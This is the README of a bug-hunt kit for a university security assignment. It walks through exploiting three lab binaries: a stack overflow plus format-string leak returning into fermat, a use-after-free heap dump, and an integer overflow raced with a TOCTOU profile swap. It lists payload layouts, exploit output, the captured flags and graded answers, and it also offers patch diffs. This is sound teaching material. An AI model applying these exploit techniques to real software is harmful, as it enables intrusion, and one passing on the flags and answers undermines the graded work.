# COMP3355 Assignment 2 — Bug-Hunt Kit (native Linux)

Everything needed to **find and prove** the three vulnerabilities without touching the
report yet: the walkthrough, the exact input files, the probe scripts and one runner that
executes every step in order.

Validated on x86-64 Linux with glibc 2.39 (Ubuntu 24.04). Section
[Troubleshooting](#troubleshooting-on-a-native-linux-box) lists the few things that depend on
your distro's glibc / tooling.

```text
bug_hunt/
├── README.md                     this file
├── inputs/
│   ├── task1/name_zero.bin       20 raw bytes: "A"*16 + int32(0)
│   ├── task1/gdb_probe.bin       32-byte name + "%65$p.%67$p" + content line
│   ├── task2/normal.txt          store/read/exit
│   ├── task2/uaf.txt             store -> delete -> read the freed index
│   ├── task2/double_free.txt     store -> delete -> delete
│   ├── task2/attack.txt          portable order-0 leak (warm-up infer + 2 frees)
│   ├── task2/heap_cmds.txt       same sequence without the warm-up, for GDB
│   ├── task3/normal_fail.txt     buy 2x Office Supplies ($860000 > $100)
│   ├── task3/overflow.txt        buy 4995x Office Supplies (wraps negative)
│   ├── task3/reload_only.txt     plain reload (no race)
│   ├── task3/profile_view.txt    show in-memory vs on-file profile
│   └── task3/vault_denied.txt    vault attempt without a key
└── scripts/
    ├── run_checks.sh             every discovery step, in order (--full adds the exploits)
    ├── task1_probe_fmt.py        %N$p sweep -> canary + PIE leak + fermat address
    ├── task1_layout.gdb          batch GDB: struct layout and content[] distances
    ├── task2_heap.gdb            batch GDB: dangling pointer and tcache fd
    ├── task3_find_qty.py         brute-force the overflowing quantities
    ├── task3_invalid_sig.py      control experiment: forged SIG before reload
    ├── task3_reload_timing.py    measures the usleep(300000) window
    └── task3_toctou.py           deterministic swap after "Signature OK"
```

## Requirements

```bash
# Debian/Ubuntu
sudo apt install -y gdb binutils python3 python3-pip
python3 -m pip install --user pwntools        # or: sudo apt install python3-pwntools

# optional but nice (heap / tcachebins / vis-heap-chunks inside gdb)
git clone https://github.com/pwndbg/pwndbg ~/pwndbg && (cd ~/pwndbg && ./setup.sh)
```

`pwndbg` is **not** required: the two bundled `.gdb` scripts use plain GDB commands only.
Manual commands in this file that need pwndbg (`heap`, `tcachebins`, `vis-heap-chunks`) are
marked as such.

## Layout assumption

Keep `bug_hunt/` and `assignment/` in the same parent directory — the default is
`Software_Security_2/bug_hunt` next to `Software_Security_2/assignment`. Nothing else is
hardcoded: every script derives paths from its own location, and every run happens with the
working directory set to the task folder (the binaries open `./flag.txt` and `./profile.dat`
relatively).

## Run everything at once

```bash
cd /path/to/Software_Security_2
bash bug_hunt/scripts/run_checks.sh            # discovery only, a few seconds
bash bug_hunt/scripts/run_checks.sh --full     # + the three supplied exploit.py files
```

Each step prints a `=== title ===` banner, the command output and a dim `expected: …` note.
The manual sections below explain *why* each step looks the way it does — do them at least
once so the report contains your own commentary.

---

# Task 1 — SecureAI MathOracle

```bash
cd assignment/task1_secureAI_mathoracle
```

## 1.1 Recon

```bash
file mathoracle
pwn checksec ./mathoracle
nm mathoracle | grep -E ' (main|chat|feedback|fermat|banner)$'
```

```text
Arch:     amd64-64-little
RELRO:    Full RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      PIE enabled

0000000000001384 T banner
0000000000001416 T chat
000000000000130c T feedback
0000000000001249 T fermat
0000000000001567 T main
```

Two conclusions: **canary + PIE + NX** means you must leak the canary and a code address and
then return into existing code; and **`fermat` is never called** by anyone — that is the
function that reads `flag.txt` (`mathoracle.c:13-21`).

> `pwn` is a pwntools console script; if it is not in `PATH`, the same information comes from
> `python3 -c 'import sys; from pwn import ELF; e=ELF(sys.argv[1], checksec=False);
> print(f"PIE={e.pie} NX={e.nx} Canary={e.canary} RELRO={e.relro}")' ./mathoracle`
> → `PIE=True NX=True Canary=True RELRO=Full`. Note that
> `ELF("./mathoracle", checksec=False).checksec()` prints **nothing** — `checksec=False`
> suppresses that output.

## 1.2 Where the overflow is

```bash
objdump -d --no-show-raw-insn mathoracle | sed -n '/<chat>:/,/^$/p' | head -40
```

```text
141e: sub    $0x1b0,%rsp          ; frame
142e: mov    %rax,-0x8(%rbp)      ; canary at rbp-0x8
1456: movl   $0xa,-0x1a0(%rbp)    ; user.balance = 10
1474: lea    -0x1b0(%rbp),%rax    ; user.name (16 bytes)
147b: mov    $0x20,%edx           ; read() 32 bytes   <-- BUG 1
14e0: lea    -0x190(%rbp),%rax    ; fb[128]
14fe: lea    -0x110(%rbp),%rax    ; content[256]
1505: mov    $0x160,%edx          ; read() 352 bytes  <-- BUG 3
```

`struct account { char name[16]; int balance; }` (`mathoracle.c:8-11`) but the program reads
**32** bytes into `name`, and `balance` sits exactly at `name + 16`.

## 1.3 Bug 1 — zero the balance

```bash
./mathoracle < ../../bug_hunt/inputs/task1/name_zero.bin \
    | grep -E 'Your name|Your balance|only leave feedback'
```

The file is 20 raw bytes: `"A"*16 + \x00\x00\x00\x00`.

```text
Your name: Welcome, AAAAAAAAAAAAAAAA
Your balance: 0
You have no credit, and you can only leave feedback.
```

`balance == 0` is what makes `chat()` call `feedback(fb)` (`mathoracle.c:57-60`), so bug 1 is
the *door* to bug 2.

## 1.4 Bug 2 — `printf(fb)` with attacker input

`mathoracle.c:29` is a bare `printf(fb);`. Note the order inside `feedback()`: it `read()`s
your bytes **before** printing `Your feedback: `, so a script must send the format string
after seeing the *previous* prompt, not after seeing `Your feedback:`.

## 1.5 Find the leak slots

```bash
python3 ../../bug_hunt/scripts/task1_probe_fmt.py
```

It sends 16 filler + `p32(0)` (balance = 0), then `%60$p.%61$p…%71$p`:

```text
  slot                 value
% 60$p                   0x1
% 61$p                 (nil)
% 62$p        0x558af60ecd80
% 63$p        0x7f5dbb867000
% 64$p        0x7ffdd901e040
% 65$p    0x12551e8eb890e000     <-- canary (low byte 0x00)
% 66$p        0x7ffdd901e050
% 67$p        0x558af60ea5b5     <-- return address (main+0x4e)
% 68$p        0x7ffdd901e0f0
% 69$p        0x7f5dbb6391ca
% 70$p        0x7ffdd901e0a0
% 71$p        0x7ffdd901e178
[+] leaked return address : 0x0000558af60ea5b5  (main+0x4e)
[+] PIE base              : 0x0000558af60e9000
[+] fermat()              : 0x0000558af60ea249
[+] stack canary          : 0x12551e8eb890e000
[*] slots used: canary %65$p, return address %67$p
```

Both slots are stable because they are fixed positions of `chat()`'s frame, which sits above
`feedback()`'s frame: `%65$p` is `chat_rbp-0x8` and `%67$p` is `chat_rbp+8`.

## 1.6 Same numbers from GDB

Batch version (used by `run_checks.sh`):

```bash
sed "s|@INPUT@|$PWD/../../bug_hunt/inputs/task1/gdb_probe.bin|" \
    ../../bug_hunt/scripts/task1_layout.gdb > /tmp/t1_layout.gdb
gdb -q -batch -x /tmp/t1_layout.gdb ./mathoracle
```

```text
>>> [1] struct account right after read(0, user.name, 0x20) <<<
name    @ rbp-0x1b0
balance @ rbp-0x1a0
0x7fff9c30fcf0:	0x41	0x41	0x41	0x41	0x41	0x41	0x41	0x41
0x7fff9c30fcf8:	0x41	0x41	0x41	0x41	0x41	0x41	0x41	0x41
0x7fff9c30fd00:	0x00	0x00	0x00	0x00	0x43	0x43	0x43	0x43
$1 = 0
$2 = 0x7fff9c30fcf0 'A' <repeats 16 times>
Welcome, AAAAAAAAAAAAAAAA
Your balance: 0
You have no credit, and you can only leave feedback.
Your feedback: 0x5ce60eb62bcad000.0x5638cc7bd5b5
BBBB
Now you can ask me any math problems, and I will answer you.

>>> [2] content[] distances in chat() <<<
$3 = 0x7fff9c30fd90
$4 = 0x7fff9c30fe98
$5 = 0x7fff9c30fea8
content -> canary         = 0x108
content -> saved rbp      = 0x110
content -> return address = 0x118
```

Interpretation: 16 × `0x41` = `name`, the four `0x00` = `balance`, then `fb[]`; and the second
overflow needs **264 bytes** of filler before the canary.

Manual version, if you prefer typing (`\gdb` only in the course Docker image, where the `gdb`
alias is broken — see [Troubleshooting](#troubleshooting-on-a-native-linux-box)):

```gdb
break *chat+0x77
break *chat+0x101
run < .../inputs/task1/gdb_probe.bin
x/24bx $rbp-0x1b0
p/d *(int*)($rbp-0x1a0)
continue
p/x ($rbp-0x8)-($rbp-0x110)
```

## 1.7 Turn the leak into addresses

```bash
python3 -c 'from pwn import ELF; e=ELF("./mathoracle", checksec=False); print(hex(e.symbols["fermat"]))'
# 0x1249
```

The leaked return address is the instruction right after `call chat` in `main`, i.e.
`main+0x4e = 0x15b5`:

```text
PIE base    = leaked_ret - 0x15b5
fermat_addr = PIE base + 0x1249
```

## 1.8 Full chain

```bash
python3 exploit.py
```

```text
[x] Starting local process './mathoracle'
[+] Return addr (main+0x4e): 0x55a683e305b5
[+] PIE base:    0x55a683e2f000
[+] fermat():    0x55a683e30249
[+] Canary:      0xed5e90c03ac0ea00
[*] Sending overflow (288 bytes)
[*] Receiving all data: Done (133B)
[*] Result:
Thinking...
Sorry, you don't have enough credit to use our AI system.
MARGIN NOTE RECOVERED: HKU{0v3rfl0w_th3_n4m3_f0rm4t_th3_st4ck}

[+] FLAG FOUND!
```

Payload = `264 filler + canary + saved rbp + fermat` = 288 bytes into
`read(0, content, 0x160)`.

---

# Task 2 — MindVault

```bash
cd assignment/task2_mindvault_memory_clinic
```

## 2.1 Recon

```bash
pwn checksec ./mindvault
```

`Canary found`, `NX enabled`, `PIE enabled`, Full RELRO — the stack is not the target here.

Relevant source facts (`mindvault.c`):

```c
#define MAXNOTES  8
#define NOTE_SIZE 96          /* user data size -> whole chunk is 0x70 */
#define MAXDUMP   512

struct note { long len; char data[]; };   /* len = first 8 bytes of the chunk */
```

```c
free(mem[idx]);            // forget():   no mem[idx] = NULL
if (len > MAXDUMP) len = MAXDUMP;         // show(): only caps the length
write(1, n->data, len);
```

## 2.2 Normal use

```bash
./mindvault < ../../bug_hunt/inputs/task2/normal.txt | tr -d '\000' \
    | grep -aE 'Stored as memory|hello|forgets everything'
```

```text
> content: Stored as memory 0.
> index: hello
> MindVault forgets everything. Except what it doesn't.
```

`store()` sets `n->len = NOTE_SIZE = 96` (`mindvault.c:39`) even for a five-letter memory, so a
normal read writes 96 bytes: `hello\n` followed by the `calloc` zero padding (`tr -d '\000'`
hides it above). Remember this — the attack replaces that fixed 96 with whatever the freed
chunk holds.

## 2.3 Bug 1 — use-after-free

`forget()` frees the chunk but leaves `mem[idx]` pointing at it, and `show()` only tests
`!mem[idx]`.

```bash
./mindvault < ../../bug_hunt/inputs/task2/uaf.txt | cat -v | tail -3 | cut -c1-160
```

```text
> index: M-!^\M->lM-`/^NM-b^@^@^@...^@^@
[ 1:store  2:read  3:delete  4:infer  0:exit ]
> MindVault forgets everything. Except what it doesn't.
```

Instead of `(empty note)` you get 512 bytes of heap (`cat -v` renders the non-printables;
`M-!` is `0xa1`, `^@` is `0x00`). Reason: after `free()`, the chunk's first eight bytes are
tcache metadata, so `n->len` is no longer the `96` that `store()` wrote — it is the encoded `fd`
pointer, a huge positive value, which `show()` clamps to `MAXDUMP = 512`.

> glibc ≥ 2.32 (safe-linking) stores `fd = chunk_addr >> 12`, which is non-zero, so a single
> `free()` is enough. On older glibc `fd` is `NULL` → `len = 0` → `(empty note)`; the
> sequences in `inputs/task2/attack.txt` free **two** notes so the top of the list has a
> non-zero `fd` on both old and new glibc.

## 2.4 Bug 2 — the double free is detected (control experiment)

```bash
./mindvault < ../../bug_hunt/inputs/task2/double_free.txt 2>&1 | tail -2
```

```text
> index: free(): double free detected in tcache 2
```

The trailing `2` is part of glibc's fixed message. Detection works by comparing the chunk's
`key` field (offset 8) with the per-thread `tcache_key`; the point is that the *freed chunk
is still reachable* through `mem[]`, so freeing it twice is a detected bug — while reading
it is not.

## 2.5 Bug 3 — the 512-byte cap does not limit the distance

`MAXDUMP` limits how many bytes are written, not how far the write reads. `infer()` allocates
a 64-byte chunk holding `TOP SECRET: <flag>` and never frees it, so the secret is a live
`0x50` chunk. If it is carved directly after a freed note, the 512-byte dump of that note
walks right into it.

```bash
./mindvault < ../../bug_hunt/inputs/task2/attack.txt | grep -a "TOP SECRET"
```

```text
TOP SECRET: HKU{fr33d_bu7_n07_f0rg0773n}
```

The input file (`inputs/task2/attack.txt`) is the portable order-0 sequence:

```text
4            <- infer #1: consumes the fresh heap so later chunks are placed predictably
1 AAAA       <- note 0
1 BBBB       <- note 1
3 0          <- free note 0
3 1          <- free note 1
4            <- infer #2: secret chunk is malloc'd right after note 1's chunk
2 1          <- read note 1 (dangling) -> 512-byte dump
0
```

Heap arithmetic to quote in the report:

```text
note chunk         0x70   = 0x10 header + 104 usable (8-byte len + 96-byte data)
secret chunk       0x50   = 0x10 header +  64 usable (malloc(64))
note 1 user data   D  = B + 8          (B = base of note 1's chunk)
secret user data   S  = B + 0x70
S - D              = 0x68 = 104 bytes   (well inside 512)
```

## 2.6 See it in GDB

Batch (plain GDB commands, works without pwndbg):

```bash
sed "s|@INPUT@|$PWD/../../bug_hunt/inputs/task2/heap_cmds.txt|" \
    ../../bug_hunt/scripts/task2_heap.gdb > /tmp/t2_heap.gdb
gdb -q -batch -x /tmp/t2_heap.gdb ./mindvault
```

```text
>>> [1] infer(): heap after both notes were freed <<<
0x55852cdda040 <mem>:	0x000055853be8e2a0	0x000055853be8e310
Inference complete. The result is classified.

>>> [2] show(): the dangling note still looks valid <<<
$1 = (struct note *) 0x55853be8e2a0     <- freed, but the pointer is still here
$2 = (struct note *) 0x55853be8e310
chunk of note 1 (freed):
0x55853be8e310:	0x0000558063bb5c2e	0x56d72736978ddcfb
0x55853be8e320:	0x0000000000000000	0x0000000000000000
0x55853be8e330:	0x0000000000000000	0x0000000000000000
n->len  (offset 0, was tcache fd)  = $3 = 0x558063bb5c2e
n->data (offset 8, was tcache key) = $4 = 0x55853be8e318 "..."
dump length is clamped to MAXDUMP = 512 by show()
```

Read that as: `mem[1]` is still `0x…310` (non-NULL, so `show()` proceeds), while the first
eight bytes of the chunk — the `len` field — now hold `0x558063bb5c2e` instead of `96`. That
value is safe-linking's encoded `fd` (`next ^ (chunk_addr >> 12)`, and `next` was NULL), which
is why it looks like a near-pointer rather than a stack/heap address. It is huge and positive,
so `show()` clamps it to 512.

Manual with pwndbg, if you want the pretty pictures for the report:

```gdb
break infer
break show
run < .../inputs/task2/heap_cmds.txt
heap
vis-heap-chunks
tcachebins
continue
x/6gx mem[1]
p/x *(long*)mem[1]
```

Verified `tcachebins` after the two frees (LIFO: note 1 first, then note 0):

```text
tcachebins
0x70 [  2]:  0x55a9541d7310 —▸ 0x55a9541d72a0 ◂— 0
0x1e0 [  1]: 0x55a9541d73d0 ◂— 0
0x55a929b75040 <mem>: 0x000055a9541d72a0  0x000055a9541d7310
```

(The `0x1e0` entry is the `FILE` object that `infer()`'s `fopen()` allocates and `fclose()`
frees; only the `0x70` bin matters for this task.)

## 2.7 Full chain

```bash
python3 exploit.py
```

```text
[*] Trying order 0: ['infer', 'store0', 'store1', 'forget0', 'forget1', 'infer', 'show1']
[x] Starting local process './mindvault'
[*] Stopped process './mindvault' (pid 14720)
[+] SUCCESS (order 0): TOP SECRET: HKU{fr33d_bu7_n07_f0rg0773n}
```

`exploit.py` tries several allocation orders and stops at the first that leaks, which is what
makes it portable across glibc versions.

---

# Task 3 — Secure Casino

```bash
cd assignment/task3_secure_casino
```

## 3.1 Recon

```bash
pwn checksec ./casino
nm casino | grep -E ' (main|shop|work|reload|vault|show_profile|new_profile|sign_line)$'
```

```text
0000000000001471 t sign_line
0000000000001596 t new_profile
0000000000001811 t shop
00000000000019f3 t work
0000000000001a4c t show_profile
0000000000001b5d t reload
0000000000001db6 t vault
0000000000001f1a T main
```

(`t` = local/static function, `T` = global; all of them are still in the symbol table because
the teacher build used `-g`.)

Two suspicious pieces of source:

```c
int total = item_price[id] * qty;      /* line 116 - 32-bit register */
if (total > g_balance) { "Not enough cash."; return; }
g_balance -= total;
```

```c
if (sig != sign_line(line1)) { "Invalid signature. Nice try."; return; }
puts("Signature OK. Contacting notary server to apply the record...");
usleep(300000);                        /* line 174 - 300 ms of nothing */
FILE *f2 = fopen(PROFILE, "r");        /* line 177 - opens the file AGAIN */
fscanf(f2, "K=%d B=%d", &g_key, &g_badge);
```

## 3.2 The multiply is 32-bit

```bash
objdump -d --no-show-raw-insn casino | sed -n '/<shop>:/,/^$/p' | grep -B2 -A3 imul
```

```text
197a: mov    (%rdx,%rax,1),%eax   ; item_price[id]   (32-bit load)
197d: mov    -0x8(%rbp),%edx      ; qty
1980: imul   %edx,%eax            ; 32-bit signed product, truncated
1983: mov    %eax,-0x4(%rbp)      ; int total
1986: mov    g_balance,%eax
198c: cmp    %eax,-0x4(%rbp)
198f: jle    19a2                 ; signed compare: total <= balance ?
```

`imul %edx,%eax` keeps only the low 32 bits, and `jle` compares them as **signed**. Office
Supplies cost `$430000`, and `qty` is only validated to `1..65535`, so the true product can
be pushed past `2^31` and come back negative.

## 3.3 Bug 1 — buy at a negative price

Ordinary purchase (2 × $430000 > $100):

```bash
./casino < ../../bug_hunt/inputs/task3/normal_fail.txt | grep -E 'Not enough|You bought'
```

```text
buy item: qty (1-65535): Not enough cash.
```

Same item, qty 4995 (`430000 × 4995 = 2 147 850 000`, which is `-2 147 117 296` as a signed
32-bit int):

```bash
./casino < ../../bug_hunt/inputs/task3/overflow.txt | grep -E 'You bought|Not enough'
```

```text
buy item: qty (1-65535): You bought 4995x Office Supplies for $-2147117296. Cash: $2147117396
```

The subtraction `g_balance -= total` with a negative `total` **adds** $2 147 117 296.

Find every usable quantity (the script requires at least $1,000,000 left, because that is the
vault entry fee):

```bash
python3 ../../bug_hunt/scripts/task3_find_qty.py
```

```text
[+] 30562 of 65535 allowed quantities wrap to a non-positive
[+] total and leave you with >= $1,000,000 (cash = 100 - total)

usable ranges:
    4995..9985    e.g. qty=4995   total= -2147117296 cash=  2147117396
   14983..19974   e.g. qty=14983  total= -2147244592 cash=  2147244692
   24971..29962   e.g. qty=24971  total= -2147371888 cash=  2147371988
   34960..39950   e.g. qty=34960  total= -2147069184 cash=  2147069284
   44948..49939   e.g. qty=44948  total= -2147196480 cash=  2147196580
   54936..59927   e.g. qty=54936  total= -2147323776 cash=  2147323876
  ... and 1 more

first quantities: [4995, 4996, 4997, 4998, 4999, 5000, 5001, 5002]
recommended      : 4995 (-> cash $2,147,117,396)
another two      : 14983, 24971 (ranges repeat every 2^32/430000 ~ 9988 quantities)
```

## 3.4 The vault needs two things

```bash
./casino < ../../bug_hunt/inputs/task3/vault_denied.txt | grep -E 'door ignores|VAULT OPEN'
```

```text
The door ignores you. (badge on file says K=0 - not authorized)
```

`vault()` (`casino.c:191-211`) requires `g_key != 0` **and**
`g_balance >= 1000000`. Money comes from bug 1; the key must come from `reload()` — and that
is where the TOCTOU lives.

## 3.5 Bug 2 — control experiment: the signature really is checked

```bash
python3 ../../bug_hunt/scripts/task3_invalid_sig.py
```

```text
[*] genuine signature : SIG=8B29733B2383A37D      (new nonce every run)
[*] wrote          : K=1 B=999999999 + SIG=0000000000000000
[*] reload said    : Invalid signature. Nice try.
```

So the check is not broken. What is broken is that the file is opened a second time after the
check, with 300 ms in between.

## 3.6 Measure the window

```bash
python3 ../../bug_hunt/scripts/task3_reload_timing.py
```

```text
[+] verified and printed 'Signature OK' after 0.001s
[+] applied the file contents after            0.303s
[+] race window                                0.302s   (usleep(300000) in reload())
```

## 3.7 Win the race

Deterministic version (waits for the string instead of guessing a sleep):

```bash
python3 ../../bug_hunt/scripts/task3_toctou.py
```

```text
[*] check passed on the genuine file - swapping profile.dat now
[+] reload applied : key=1 badge=999999999
[+] in memory now  : name=tester key=1 badge=999999999 cash=$100
[+] key=1 and a huge badge came from a file that was never verified
```

Manual two-terminal version, if you want to demonstrate it live:

```bash
# terminal A
cd assignment/task3_secure_casino && ./casino      # name: tester, then wait at the menu

# terminal B - replace the record during the 300 ms pause
cat > /tmp/forged.dat <<'EOF'
K=1 B=1 N=hacker
SIG=ignored
EOF

# terminal A: choose 5 (reload) and, the moment you see "Signature OK", run in terminal B:
cp /tmp/forged.dat profile.dat
# terminal A then prints: Profile applied: key=1 badge=1
```

The forged second line is never verified in the "use" phase: `reload()` only `fscanf`s
`K=%d B=%d` from the reopened file.

## 3.8 Full chain

```bash
python3 exploit.py
```

```text
[*] Using qty=4995 for Office Supplies overflow
[*] Phase 1: Buying Office Supplies with overflow qty...
  You bought 4995x Office Supplies for $-2147117296. Cash: $2147117396
[*] Phase 2: TOCTOU attack on reload()...
  CHECK passed, swapping profile.dat NOW...
  profile.dat swapped to malicious!
  reload continued: . Contacting notary server to apply the record...
[*] Phase 3: Opening vault...
  Profile applied: key=1 badge=1
VAULT OPEN. The house's one true secret:
HKU{0v3rfl0w_th3_pr1c3_r4c3_th3_f1l3}

[+] FLAG FOUND!
```

(The menu prompts are interleaved with the exploit's own prints; only the lines above matter.)

---

# Report checklist — which step produces each answer

**Task 1 (40 pts)**

| Q | Asked for | Evidence in this kit |
|---|-----------|----------------------|
| 1 | Source line numbers of both overflows + unsafe format call | `mathoracle.c:53` (`read` 0x20 into `name[16]`), `mathoracle.c:63` (`read` 0x160 into `content[256]`), `mathoracle.c:29` (`printf(fb)`); disassembly in §1.2 |
| 2 | GDB probing that identifies `%65$p` / `%67$p` | §1.5 script output + §1.6 GDB frame dump (screenshots of both, same run) |
| 3 | Which `main` instruction the leak points at, base → target | §1.7: leaked `main+0x4e = 0x15b5`, `base = leak - 0x15b5`, `target = base + fermat(0x1249)` |
| 4 | Stack frame diagram at the second overflow, every byte justified | §1.6 distances: 264 filler, canary at `rbp-0x8`, saved rbp at `rbp`, ret at `rbp+8`; `read` limit 0x160 = 352 ≥ 288 |
| 5 | Screenshot of the flag | §1.8 |

**Task 2 (30 pts)**

| Q | Asked for | Evidence |
|---|-----------|----------|
| 1 | Line creating the dangling pointer; what `mem[idx]` holds | §2.3 + `mindvault.c:81` (`free` without `mem[idx] = NULL`); it still holds the chunk address, now on the tcache list |
| 2 | First 16 bytes of freed user data | §2.6: offset 0 = encoded `fd` (safe-linking `ptr ^ (chunk >> 12)`), offset 8 = `key` (`tcache_key`) |
| 3 | Why the read goes far beyond the chunk; what the cap misses | §2.3/§2.5: `len` comes from the chunk itself, cap limits the *count* not the *distance* |
| 4 | Heap layout after each operation, incl. top chunk | §2.5 arithmetic + §2.6 `heap`/`vis-heap-chunks` screenshots; add the top chunk line from `heap` |
| 5 | Double delete and detection | §2.4 abort message + `key == tcache_key` comparison |
| 6 | Screenshot of the leaked classified line | §2.5/§2.7 |

**Task 3 (30 pts)**

| Q | Asked for | Evidence |
|---|-----------|----------|
| 1 | Wrap-around at bit/hex level + receipt | §3.2 `imul` + §3.3: `430000*4995 = 0x8007_8E10` → signed `0x80078E10` = −2147117296, original receipt line |
| 2 | Two more quantities that reach ≥ $1,000,000 | §3.3 script: 14983 (`-2147207408`) and 24971, plus the full ranges; explain they are `ceil(2^31/430000)` steps apart |
| 3 | Check vs use, the 300 ms delay, trigger output, screenshots | §3.5 (control), §3.6 (timing), §3.7 (swap on "Signature OK") |
| 4 | Diff patches for both bugs | see below |
| 5 | Screenshot of the vault opening | §3.8 |

---

# Task 3 patch suggestions (report Q4)

```diff
--- a/casino.c
+++ b/casino.c
@@ -111,15 +111,16 @@ static void shop(void) {
     int qty = ask_int("qty (1-65535): ");
     if (qty < 1 || qty > MAXQTY) {
         puts("The cash register refuses.");
         return;
     }
-    int total = item_price[id] * qty;      /* the register is old and 32-bit */
+    long long total = (long long)item_price[id] * qty;   /* no 32-bit wrap */
     if (total > g_balance) {
         puts("Not enough cash.");
         return;
     }
-    g_balance -= total;
-    printf("You bought %dx %s for $%d. Cash: $%d\n",
+    g_balance -= (int)total;
+    printf("You bought %dx %s for $%lld. Cash: $%d\n",
            qty, item_name[id], total, g_balance);
 }
```

```diff
--- a/casino.c
+++ b/casino.c
@@ -169,20 +169,14 @@ static void reload(void) {
     if (sig != sign_line(line1)) {
         puts("Invalid signature. Nice try.");
         return;
     }
     puts("Signature OK. Contacting notary server to apply the record...");
     usleep(300000);                      /* the notary server is very slow */
 
-    /* --- use: signature already verified, no need to check twice --- */
-    FILE *f2 = fopen(PROFILE, "r");
-    if (!f2) {
-        puts("Profile vanished?!");
-        return;
-    }
-    if (fscanf(f2, "K=%d B=%d", &g_key, &g_badge) != 2) {
+    /* --- use: apply the SAME bytes that were verified, never reopen --- */
+    if (sscanf(line1, "K=%d B=%d", &g_key, &g_badge) != 2) {
         puts("Corrupt profile.");
-        fclose(f2);
         return;
     }
-    fclose(f2);
     printf("Profile applied: key=%d badge=%d\n", g_key, g_badge);
 }
```

The root cause is the second `fopen`; applying the already-verified in-memory line removes
the window entirely. (Defensive alternative: `open(O_RDONLY)`, `fstat`, read the fd, verify,
then apply from the buffer — one open, one file description, no path re-resolution.)

---

# Troubleshooting on a native Linux box

**The binaries are x86-64 ELF.** `file mathoracle` says `ELF 64-bit LSB pie ... x86-64`. On an
ARM laptop, run them under `qemu-x86_64` (or, simpler, do the labs on an x86-64 host).

**`gdb` prints `ModuleNotFoundError: No module named 'pwndbginit'`** — that broken alias
exists only in the course Docker image (`/root/.bashrc`). On your own machine plain `gdb`
works. If you run inside that image, use `\gdb` (bypasses the alias) or
`echo 'alias gdb=/usr/bin/gdb' >> ~/.bashrc && source ~/.bashrc`.

**No pwndbg.** `heap`, `vis-heap-chunks`, `tcachebins`, `malloc-chunk` are pwndbg commands.
Without them, use the plain-GDB equivalents this kit already uses:
`p mem[i]`, `x/6gx mem[i]`, `x/2gx &mem`, `info proc mappings`, and `p main_arena` (glibc
symbols are present in debug builds of glibc only — usually not available, so stick to the
chunk contents). The bundled `.gdb` scripts deliberately avoid pwndbg.

**"I deleted a note once and the read says `(empty note)`."** Your glibc is older than 2.32
(no safe-linking): a single free stores `fd = NULL`, so `len = 0`. Free two notes (as in
`inputs/task2/attack.txt`) so the head of the tcache list has a non-zero `fd`.

**Double-free message differs.** glibc ≥ 2.29 prints `free(): double free detected in tcache
2`; much older glibc (no tcache) prints `double free or corruption (fasttop)`. Both are
correct evidence — quote what your machine prints.

**"How do I know the leak offsets hold on my machine?"** The offsets are properties of the
*supplied binary* (`chat` frame layout: `-0x1b0`, `-0x1a0`, `-0x110`, canary `-0x8`), not of
glibc, so `0x108` / `0x1249` / `0x15b5` do not change. Only heap placement (Task 2) and the
tcache encoding depend on glibc.

**ASLR.** Keep it on (`cat /proc/sys/kernel/randomize_va_space` → `2`). GDB disables ASLR for
the inferior by default, so addresses inside a GDB session differ from a normal run — that is
expected; the exploit leaks its own addresses at runtime. If a hardcoded address "works in
gdb but not outside", that is the reason.

**`ptrace: Operation not permitted` when attaching** to an already running process:
`sudo sysctl -w kernel.yama.ptrace_scope=0` (or just `run` the program from inside gdb, which
needs no attach permission).

**`pwn: command not found`.** `pwn` lives in `~/.local/bin` when installed with `pip install
--user`. Either add it to `PATH` or use the `python3 -c 'from pwn import ELF; ...'` form used
in this README.

**Program prints `(missing)` / `No profile on file.` / exits immediately.** You are in the
wrong directory. `flag.txt` and `profile.dat` are opened as `./flag.txt` and `./profile.dat`;
always `cd` into the task folder first (all scripts here do that for you).

**"Corrupt profile." instead of "Invalid signature."** The file needs two lines and the
signature must start with `SIG=`. `reload()` calls `fgets` twice; a one-line file fails the
read, a bad hex value fails `sscanf`.

**Don't use the root-level `exploit_task1.py`.** It waits for a prompt that the binary only
prints *after* the first `read()`, so it deadlocks. Use `task1_secureAI_mathoracle/exploit.py`
(and this kit's `task1_probe_fmt.py` for the discovery step).

**Cleanup.** `casino` writes a fresh `profile.dat` at startup (new nonce every time), so whatever
is on disk is replaced on the next run. `run_checks.sh` snapshots the file at the start and puts
it back at the end; if you ran the binaries by hand and want the tracked version back:

```bash
git checkout -- Software_Security_2/assignment/task3_secure_casino/profile.dat
```

---

# Verified flags

| Task | Flag | Obtained by |
|------|------|-------------|
| 1 | `HKU{0v3rfl0w_th3_n4m3_f0rm4t_th3_st4ck}` | name overflow → `printf(fb)` leak → canary-preserving overflow returning into `fermat` |
| 2 | `HKU{fr33d_bu7_n07_f0rg0773n}` | dangling note + 512-byte dump reaching the `infer()` secret chunk |
| 3 | `HKU{0v3rfl0w_th3_pr1c3_r4c3_th3_f1l3}` | 32-bit price overflow + `profile.dat` swap during the 300 ms reload window |

Cross-check the strings you see against `assignment/task*/flag.txt` — but the report must show
the program printing them, not `cat`.




